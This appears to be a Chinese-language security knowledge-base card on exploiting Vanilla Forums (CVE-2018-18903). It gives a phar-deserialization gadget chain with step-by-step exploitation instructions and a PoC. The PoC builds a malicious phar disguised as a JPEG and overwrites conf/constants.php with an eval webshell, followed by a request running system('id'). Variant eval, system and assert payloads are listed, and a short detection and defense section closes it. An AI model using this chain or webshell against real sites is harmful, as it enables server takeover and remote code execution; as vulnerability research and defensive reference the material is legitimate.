---
id: web-php-deserialization-vanilla-gdn-configuration-source-pop-arbitrary-config-write
title: Vanilla Gdn_Configuration → Gdn_ConfigurationSource phar POP 链：format 变量名注入拼出 PHP 语句、tempnam+rename 任意写文件，覆盖 conf/constants.php 绕过 exit 执行代码
type: scenario
domain: web
path: web/php/deserialization
technique: vanilla-gdn-configuration-source-pop-format-rename-config-write
tags:
- php
- phar
- deserialization
- pop-chain
- vanilla
- file-write
- eval
- rce
- config-file
cve:
- CVE-2018-18903
severity: critical
confidence: high
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1404
  verified_at: '2026-12-20T03:29:42+08:00'
  notes: 已对照原文核对（Gdn_Configuration/ConfigurationSource 源码、format 变量名注入、tempnam+rename、写文件内容）；未实测 PoC
url: /docs/web/php/deserialization/web-php-deserialization-vanilla-gdn-configuration-source-pop-arbitrary-config-write/
draft: false
kb_aliases:
- Gdn_Configuration POP 链
- Gdn_ConfigurationSource save 任意文件写入
- Vanilla 论坛 POP 链
- phar destruct 覆盖配置文件 getshell
- conf/constants.php 覆盖 RCE
- Gdn_Configuration format 变量名注入
---

## 一句话结论

Vanilla 论坛自带类的反序列化链：`Gdn_Configuration::__destruct()` 在 autoSave 为真时调 `shutdown()`，遍历 `$this->sources` 逐个调 `shutdown()`；`Gdn_ConfigurationSource::shutdown()` 在 `Dirty` 为真时调 `save()`，其 `Type='file'` 分支把 `Group` 属性当作 `Gdn_Configuration::format($data, ['VariableName'=>$group, ...])` 的 PHP 变量名（无标识符校验）拼出配置源码，`file_put_contents(tempnam(PATH_CONF,'config'), $fileContents)` 后再 `rename($tmpFile, $this->Source)` 写到任意路径——把 `Source` 指向运行时会被 include 的 `conf/constants.php`（或 `conf/config.php`），文件头 `if (!defined('APPLICATION')) exit();` 守卫因 APPLICATION 已定义而失效，`$a=eval($_GET[c]);//[''] = '';` 被直接执行，得到任意 PHP 代码执行。

## 原理

- **第 1 跳：Gdn_Configuration::__destruct()**（`library/core/class.configuration.php` 一带）
  ```php
  class Gdn_Configuration extends Gdn_Pluggable {
      public function shutdown() {
          foreach ($this->sources as $source) {   // 2
              $source->shutdown();                // 3
          }
      }
      public function __destruct() {
          if ($this->autoSave) {                  // 0
              $this->shutdown();                  // 1
          }
      }
  }
  ```
  `sources` 数组元素可为任意对象，调用其 `shutdown()` 方法（原文特意选"真有 shutdown 方法的类"而非依赖 `__call` 的对象）。原文 PoC 的 `Gdn_Configuration` 未显式给 `autoSave` 赋值却能触发，说明当时版本类定义中 `autoSave` 默认即为真（若目标版本不同，可在元数据对象里显式设 `autoSave=true`）。
- **第 2 跳：Gdn_ConfigurationSource::shutdown() → save()**（`library/core/class.configurationsource.php`）
  ```php
  public function shutdown() {
      if ($this->Dirty) { $this->save(); }        // 4 5
  }
  public function save() {
      if (!$this->Dirty) { return null; }
      ...
      switch ($this->Type) {                      // 6
          case 'file':
              if (empty($this->Source)) { trigger_error(...); }
              $checkWrite = $this->Source;
              if (!file_exists($checkWrite)) { $checkWrite = dirname($checkWrite); }
              if (!is_writable($checkWrite)) { throw new Exception(...); }
              $group = $this->Group;              // 7
              $data = &$this->Settings;
              ...
              $options = [
                  'VariableName' => $group,       // 8
                  'WrapPHP' => true,
                  'ByLine' => true
              ];
              if ($this->Configuration) { $options = array_merge($options, $this->Configuration->getFormatOptions()); }
              $fileContents = Gdn_Configuration::format($data, $options);   // 9
              ...
              $tmpFile = tempnam(PATH_CONF, 'config');
              $result = false;
              if (file_put_contents($tmpFile, $fileContents) !== false) {   // 14
                  chmod($tmpFile, 0775);
                  $result = rename($tmpFile, $this->Source);                // 15
              }
  ```
  全部关键属性（`Type`、`Source`、`Group`、`Settings`、`Dirty`）都能从 phar metadata 反序列化注入：`Source` 不存在时只校验 `dirname(Source)` 可写；`$tmpFile` 由 `tempnam(PATH_CONF, 'config')` 在 conf 目录创建，写入后 **`rename($tmpFile, $this->Source)`**，`rename` 会覆盖已存在的目标文件——任意文件写。
- **第 3 跳：format() 变量名注入拼 PHP**
  ```php
  public static function format($data, $options = []) {
      ...
      $variableName = val('VariableName', $options);          // 10 = Group
      $wrapPHP = val('WrapPHP', $options, true);
      $safePHP = val('SafePHP', $options, true);
      ...
      if ($wrapPHP) { $firstLine .= "<?php "; }
      if ($safePHP) { $firstLine .= "if (!defined('APPLICATION')) exit();"; }   // 11
      if (!empty($firstLine)) { $lines[] = $firstLine; }
      if (!is_array($data)) { return $lines[0]; }
      foreach ($data as $key => $value) {
          ...
          if ($formatStyle == 'Array') {
              $prefix = '$'.$variableName."[".var_export($key, true)."]";       // 12
          }
          ...
          $formatter($lines, $prefix, $value);     // 生成: $prefix = <value>;
      }
      if ($byLine) {
          $session = Gdn::session();
          $user = $session->UserID > 0 && is_object($session->User) ? $session->User->Name : 'Unknown';
          $lines[] = '';
          self::formatComment('Last edited by '.$user.' ('.remoteIp().') '.Gdn_Format::toDateTime(), $lines);
      }
      return implode(PHP_EOL, $lines);
  }
  ```
  `$prefix = '$'.$variableName."[".var_export($key, true)."]"` 对变量名不做 PHP 标识符校验，直接拼进源码行并补 ` = <value>;`。取 `Group = 'a=eval($_GET[c]);//'`、`Settings = ['' => '']`，生成：
  ```php
  <?php if (!defined('APPLICATION')) exit();
  $a=eval($_GET[c]);//[''] = '';

  // Last edited by Unknown (172.16.175.1)2018-09-16 00:59:01
  ```
  `$a=eval($_GET[c]);//` 把整行变成合法语句，末尾 `[''] = '';` 被 `//` 注释吞掉。
- **第 4 跳：绕过 exit 拿 RCE**：第一行 `if (!defined('APPLICATION')) exit();` 只在 `APPLICATION` 未定义时才退出。覆盖 `conf/constants.php`（或 `conf/config.php`）这类在运行期**已被 include、此时 APPLICATION 已定义**的配置文件即可绕过 `exit`；原文为避免破坏应用，最终选择覆盖 `conf/constants.php`（"干净利落"）。随后请求 `/?c=system('id');` 即执行。
- **路径约束**：原文指出 `__destruct` 触发时 PHP 无法取得服务器所在目录，`Source` 不能用相对路径，需先泄漏/确定站点根路径（PoC 写死 `/var/www/html/conf/constants.php`）；PoC 还设置了 `Dirty = true` 与 `ClassName = "Gdn_ConfigurationSource"`（Gdn_Pluggable 习惯属性）。
- **注意 save() 的默认配置分支**：若 `Source == Gdn::config()->defaultPath()`，代码会走日志/`ConfigError` 分支，并在 `Settings` 不含 `Database` 键时 `return false`（不落盘）。原文实际选择 `conf/constants.php` 绕开此分支；若指向默认 config 路径，需让 `Settings` 带上 `Database` 键。
- **注意数据形态**：`format()` 对非数组 `$data` 只返回第一行（`<?php if (!defined('APPLICATION')) exit();`），没有任何注入行——所以 `Settings` 必须是数组。

## 触发条件

- 目标为含 `Gdn_Configuration` / `Gdn_ConfigurationSource` 类的 Vanilla Forums 版本（CVE-2018-18903；原文基于当时 GitHub 最新源码复现，未给出明确版本区间，官方未提供 CVE）。
- 存在把攻击者可控数据送进 `phar://` 文件函数的入口并能送达 phar 文件（本案例为未授权的 `fetchPageInfo` → 攻击者 HTML `<img src="phar://…">` → `getimagesize`，见关联触发卡）。
- PHP 版本在打开 `phar://` 时自动反序列化 metadata（该时代 PHP 8.0 之前）。
- Web 进程对 conf 目录（PATH_CONF，tempnam 所在目录）及目标 `Source` 有写权限，`rename` 目标与 PATH_CONF 同一文件系统；已知站点绝对路径。
- 被覆盖文件（constants.php / config.php）在运行期被 include 且此时 `APPLICATION` 已定义。

## 利用步骤

1. 确认目标存在上述 Vanilla 类、phar 触发入口可达，并通过泄漏（报错页/上传回显/已知部署路径）确定站点绝对路径。
2. 构造 metadata：`new Gdn_Configuration()`，其 `sources['si']` = `new Gdn_ConfigurationSource()`；设置 `Type='file'`、`Source='/var/www/html/conf/constants.php'`、`Group='a=eval($_GET[c]);//'`、`Settings['']=''`、`Dirty=true`、`ClassName='Gdn_ConfigurationSource'`。
3. 生成 phar（stub `<?php __HALT_COMPILER(); ?>`）并改名图片后缀，按触发卡放到服务器（上传并记录文件名；Windows 可用 UNC 共享）。
4. 经触发入口（如 `fetchPageInfo` 拉取攻击者 HTML 的 `phar://…` img src）让 `getimagesize('phar://…')` 打开 phar → metadata 反序列化 → `__destruct` → `shutdown()` → `save()` → `format()` 生成含 `$a=eval($_GET[c]);//[''] = '';` 的配置 → `file_put_contents(tempnam(...))` → `rename` 覆盖 `conf/constants.php`。
5. 请求 `http://target/?c=system('id');` 执行命令（原文 exp 先 `?c=phpinfo();` 验证，后 `system('id')` 回显 `uid=33(www-data)`）。

## PoC

```php
// phar metadata 对象图（原文 exp 的 POP 链部分）
class Gdn_ConfigurationSource {
    public function __construct() {
        $this->Type = "file";
        $this->Source = "/var/www/html/conf/constants.php";
        $this->Group = 'a=eval($_GET[c]);//';
        $this->Settings[""] = "";
        $this->Dirty = true;
        $this->ClassName = "Gdn_ConfigurationSource";
    }
}
class Gdn_Configuration {
    public $sources = [];
    public function __construct() {
        $this->sources['si'] = new Gdn_ConfigurationSource();
    }
}

$phar = new Phar('poc.phar');
$phar->startBuffering();
$phar->addFromString('test.txt', 'text');
$phar->setStub('<?php __HALT_COMPILER(); ?>');
$phar->setMetadata(new Gdn_Configuration());
$phar->stopBuffering();
rename("poc.phar", "poc.jpg");
```

被写出的文件内容（rename 覆盖到 `conf/constants.php`）：

```php
<?php if (!defined('APPLICATION')) exit();
$a=eval($_GET[c]);//[''] = '';

// Last edited by Unknown (172.16.175.1)2018-09-16 00:59:01
```

利用（请求）：

```text
GET /?c=system('id'); HTTP/1.1
Host: <target>
# 回显: uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

## 变体与关联

- 关联（触发入口）：[[web-php-deserialization-vanilla-fetchpageinfo-ssrf-html-img-phar-getimagesize]] — 本 POP 链的 phar 由未授权 `fetchPageInfo` 抓取攻击者 HTML 的 `<img src="phar://…">` 送进 `getimagesize` 触发。
- 变体：`Group` 里注入的语句不限于 eval，生成行形如 `$<Group>[<key>] = <value>;`——例如 `a=system($_GET[c]);//`、`a=assert($_POST[c]);//` 均可；用 `//` 注释掉尾部 `[''] = '';` 即可。
- 变体：`Source` 可指向任何被 include 的 PHP 文件。原文还提到理论上可覆盖 `conf/config.php`；但源码里 `Source == Gdn::config()->defaultPath()` 且 `Settings` 无 `Database` 键时会提前 `return false`，走此路径需让 `Settings` 带 `Database` 键。
- 约束：`tempnam(PATH_CONF,'config')` 的临时文件建在 conf 目录，`rename` 仅在同一文件系统内成功（跨分区失败）；`Source` 父目录需对 Web 进程可写。
- 边界：PHP 8.0+ 不再在打开 phar 时自动反序列化 metadata；conf 目录只读 / `open_basedir` 限制 / 无绝对路径 / 无 phar 触发入口时链不成立；目标版本类结构（属性名 `autoSave`、`sources`、`Type`、`Group`、`Settings`、`Dirty`、`Source`）需与上述源码一致。

## 检测与防御

- 检测：`conf/constants.php`、`conf/config.php` 等出现可疑内容（`eval(`、异常变量名、末尾 `// Last edited by Unknown` 注释）；conf 目录出现 `config*` 临时文件后消失；上传文件中出现 `__HALT_COMPILER();`/phar manifest 结构；触发入口请求含 `phar://`；随后 `?c=` 参数携带系统命令。
- 防御：升级修复版本；在触发侧对 `absoluteSource` 做 scheme 白名单、不对用户可控路径调用 `getimagesize()`（见关联卡）；升级 PHP 8+ 或 `stream_wrapper_unregister('phar')`；部署上令 conf 目录对 Web 进程只读；`Gdn_Configuration::format()` 对 `VariableName` 做合法 PHP 标识符校验（如 `preg_match('/^[a-zA-Z_][a-zA-Z0-9_]*$/')`）；`Gdn_ConfigurationSource::save()` 限定可写路径白名单。
